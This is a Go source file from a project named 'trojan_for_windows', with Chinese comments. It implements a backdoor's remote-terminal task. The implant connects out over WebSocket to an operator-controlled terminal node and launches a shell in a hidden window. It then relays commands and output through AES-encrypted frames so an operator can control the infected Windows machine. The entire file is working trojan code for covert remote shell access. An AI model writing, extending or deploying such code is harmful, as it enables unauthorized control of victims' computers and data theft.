package core

import (
	"context"
	"encoding/hex"
	"errors"
	"os/exec"
	"strings"
	"sync"
	"syscall"

	"github.com/gorilla/websocket"
	"golang.org/x/text/encoding/simplifiedchinese"
	"trojan_for_windows/tools"
)

// PTY 建立超级终端会话。
//
// 任务内容格式（master 拼装，格式契约见 openspec/specs/beacon-protocol）：
//
//	终端节点ws地址|16位会话密钥|可执行路径
//
// 与旧版实现的关键差异：不再回连自己的控制面下标，而是直连独立终端节点
// （pty_worker）的随机路由——终端通道与后门传输方式解耦，HTTP 轮询的后门
// 一样可以发起出站 WebSocket 连接。
//
// 会话密钥是 pty_worker 按会话铸发的一次性凭证（单次使用、短 TTL）；
// 节点接入密钥不会出现在任务内容里。
//
// Windows 侧没有真 PTY：这里用隐藏窗口 + 管道承载交互式 shell，
// 输入按行缓冲并转 GBK 编码（与旧版行为一致）。
func PTY(newkey string, task_type string, task_time int64, task_content string) string {
	pty_addr := ""
	pty_key := ""
	exec_cmd := ""
	if task_content != "" {
		parts := strings.SplitN(task_content, "|", 3)
		if len(parts) == 3 && parts[0] != "" && parts[1] != "" && parts[2] != "" {
			pty_addr = parts[0]
			pty_key = parts[1]
			exec_cmd = parts[2]
		} else {
			TaskRetInfo(newkey, "参数错误", task_time)
			return ""
		}
	} else {
		TaskRetInfo(newkey, "参数为空", task_time)
		return ""
	}
	// 连接终端节点：type=t 表示后门侧，key 为按会话铸发的一次性凭证
	url := pty_addr + "?type=t&key=" + pty_key
	// 带上密文格式能力通告：终端节点据此选择回帧格式（未声明的一律旧格式）。
	ws, err_conn := dialDataPlane(url, cipherCapabilityHeader())
	if err_conn != nil {
		TaskRetInfo(newkey, "终端节点连接错误！"+err_conn.Error(), task_time)
		return ""
	}
	defer ws.Close()
	// 按 0xB3 第 2 段的长度选定帧密钥：32 个十六进制字符 = 会话密钥模式，
	// 16 个字符 = 存量共享密钥模式（部署级通讯密钥）。长度是 pty_worker
	// 铸发时的自描述，本端永远镜像服务端，不做试解。
	frameKey, keyErr := ptyFrameKey(pty_key)
	if keyErr != nil {
		TaskRetInfo(newkey, "会话密钥非法："+keyErr.Error(), task_time)
		return ""
	} //执行命令
	ctx, cancel := context.WithCancel(context.Background())
	cmd := exec.CommandContext(ctx, exec_cmd)
	cmd.SysProcAttr = &syscall.SysProcAttr{
		HideWindow: true,
	}
	cmd_stdin, err_stdin := cmd.StdinPipe()
	if err_stdin != nil {
		TaskRetInfo(newkey, "获取标准输入错误"+err_stdin.Error(), task_time)
		cancel()
		return ""

	}
	cmd_stdout, err_stdout := cmd.StdoutPipe()
	if err_stdout != nil {
		TaskRetInfo(newkey, "获取标准输出错误"+err_stdout.Error(), task_time)
		cancel()
		return ""

	}
	err_start_cmd := cmd.Start()
	if err_start_cmd != nil {
		TaskRetInfo(newkey, "执行程序错误"+err_start_cmd.Error(), task_time)
		cancel()
		return ""
	}
	ex_str := ""
	var exMu sync.Mutex // ex_str 由输入协程写、输出协程读
	var wsMu sync.Mutex // 输入回显与命令输出两个协程都会写 WS，gorilla 不允许并发写
	sendWS := func(data []byte) error {
		wsMu.Lock()
		defer wsMu.Unlock()
		return ws.WriteMessage(websocket.TextMessage, data)
	}
	// stop 结束会话：杀掉子进程并关闭管道，让阻塞中的 stdout 读取立即返回。
	var stopOnce sync.Once
	stop := func() {
		stopOnce.Do(func() {
			cancel()
			_ = cmd_stdin.Close()
			_ = cmd_stdout.Close()
			_ = ws.Close()
		})
	}
	defer func() { _ = cmd.Wait() }()
	defer stop()

	// 密文格式协商状态（按会话存放，跨读写两个协程共享，内部加锁）。
	// 终端节点回帧用新格式后，本会话的上行帧才切到随机 IV 新格式。
	cs := tools.NewCipherState()

	// 能力声明帧：用会话密钥加密（本端与终端节点都持有它），声明本端
	// 支持的密文格式。走加密的首帧而不是明文请求头——请求头可以被
	// 链路上的攻击者剥掉，放在那里就等于没有声明。
	// 终端节点解不开就当旧格式数据帧处理（存量后门），向后兼容。
	if frameKey != "" {
		capFrame := tools.AESEncryptV3(tools.CipherCapabilityFrame(tools.CipherVersion3Int),
			frameKey, tools.CipherAAD(tools.CipherAADDirectionRequest, tools.CipherSubjectFromKey(frameKey)))
		_ = ws.WriteMessage(websocket.TextMessage, []byte(capFrame))
		// 声明帧已发出，本端随后的帧必须走 v3：pty_worker 收到合法的 v3
		// 声明帧后必然按 v3 回帧。只发声明不置位会让本端继续用旧格式，
		// 节点按 v3 解不开，终端会话刚配对就断。
		cs.SetDeclared(tools.CipherVersion3Int)
		cs.SetPeerV3(true)
	}

	go func() {
		strs := ""
		for {
			_, message, err := ws.ReadMessage()
			if err != nil {
				stop()
				return
			}

			cs.Observe(string(message))
			// 解密判据必须区分「解密失败」与「解密成功但明文为空」：
			// AESDecrypt 对两者都返回空串，用空串判失败会把合法空明文
			// （终端的正常空输出）误判成密钥不匹配并杀掉子进程。
			msg_str, dec_ok := cs.DecryptAAD(string(message), frameKey,
				tools.CipherAAD(tools.CipherAADDirectionResponse, tools.CipherSubjectFromKey(frameKey)))
			if !dec_ok {
				// 解密失败（两侧密钥模式不一致）：不得把字节当作终端输入投递，
				// 直接结束会话，让浏览器/操作员看到连接关闭。
				stop()
				return
			}
			// 一帧里可能同时带多个字符（AI 中转发整行命令，浏览器按单键发）。
			// 按字符处理：DEL 删一个字符；\r 或 \n 都视为回车并执行当前行。
			for _, r := range msg_str {
				switch {
				case r == 127:
					if rs := []rune(strs); len(rs) > 0 {
						strs = string(rs[:len(rs)-1])
					}
				case r == '\r' || r == '\n':
					if strs == "" {
						continue
					}
					// 将 utf-8 编码字符转为 gbk 编码
					gbk_msg, err_gbk := simplifiedchinese.GBK.NewEncoder().Bytes([]byte(strs))
					if err_gbk != nil {
						continue
					}
					if _, err := cmd_stdin.Write(append(gbk_msg, '\n')); err != nil {
						stop()
						return
					}
					exMu.Lock()
					ex_str = strs + "\n"
					exMu.Unlock()
					strs = ""
				default:
					strs += string(r)
				}
			}
			// 回显输入的字符到前端：必须按「后门 → 终端节点」方向重新加密，
			// 不能把节点发来的原帧直接回传——原帧是 Response 方向密文，回传后
			// 节点会按 Request 方向解，必然认证失败并杀掉整条会话。
			echoFrame := cs.EncryptAAD(msg_str, frameKey,
				tools.CipherAAD(tools.CipherAADDirectionRequest, tools.CipherSubjectFromKey(frameKey)))
			if err := sendWS([]byte(echoFrame)); err != nil {
				stop()
				return
			}
		}
	}()
	//设置读取缓冲区
	buf := make([]byte, 1024)
	TaskRetInfo(newkey, "连接成功", task_time)
	for {
		//读取标准输出信息
		n, err := cmd_stdout.Read(buf)
		data_ret := buf[:n]
		//解决xterm.js会多接收一个命令显示的BUG
		exMu.Lock()
		lastCmd := ex_str
		exMu.Unlock()
		if string(data_ret) == lastCmd && len(data_ret) >= 2 {
			data_ret = data_ret[len(data_ret)-2:] //只要后面的 /r/n 就可以了，不要前面的字符串
		}
		if err != nil {
			//如果标准输出错误，则读取标准错误输出信息
			break
		}
		if n == 0 {
			continue
		}
		output_utf8, err_gbktoutf8 := simplifiedchinese.GBK.NewDecoder().Bytes(data_ret)
		pty_cry_data := ""
		if err_gbktoutf8 != nil {
			pty_cry_data = cs.EncryptAAD(err_gbktoutf8.Error(), frameKey,
				tools.CipherAAD(tools.CipherAADDirectionRequest, tools.CipherSubjectFromKey(frameKey)))

		} else {
			pty_cry_data = cs.EncryptAAD(string(output_utf8), frameKey,
				tools.CipherAAD(tools.CipherAADDirectionRequest, tools.CipherSubjectFromKey(frameKey)))
		}
		if err := sendWS([]byte(pty_cry_data)); err != nil {
			break
		}
	}
	stop()
	return ""
}

// ptySessionKeyLen 是终端会话密钥的字节长度（AES-128）。
//
// 与文件面的凭据握手无关：终端会话密钥由 pty_worker 按会话铸发，
// 0xB3 第 2 段恒为 32 个十六进制字符。
const ptySessionKeyLen = 16

// ptyFrameKey 解出 0xB3 第 2 段的终端帧密钥。
//
// 会话密钥由 pty_worker 按会话铸发，恒为 32 个十六进制字符（解码后 16 字节）。
// 本端不持任何部署级共享密钥，长度不符即视为参数错误。
func ptyFrameKey(sessionKey string) (string, error) {
	if len(sessionKey) != 2*ptySessionKeyLen {
		return "", errors.New("会话密钥长度非法（应为 32 个十六进制字符）")
	}
	raw, err := hex.DecodeString(sessionKey)
	if err != nil || len(raw) != ptySessionKeyLen {
		return "", errors.New("会话密钥不是合法的十六进制文本")
	}
	return string(raw), nil
}
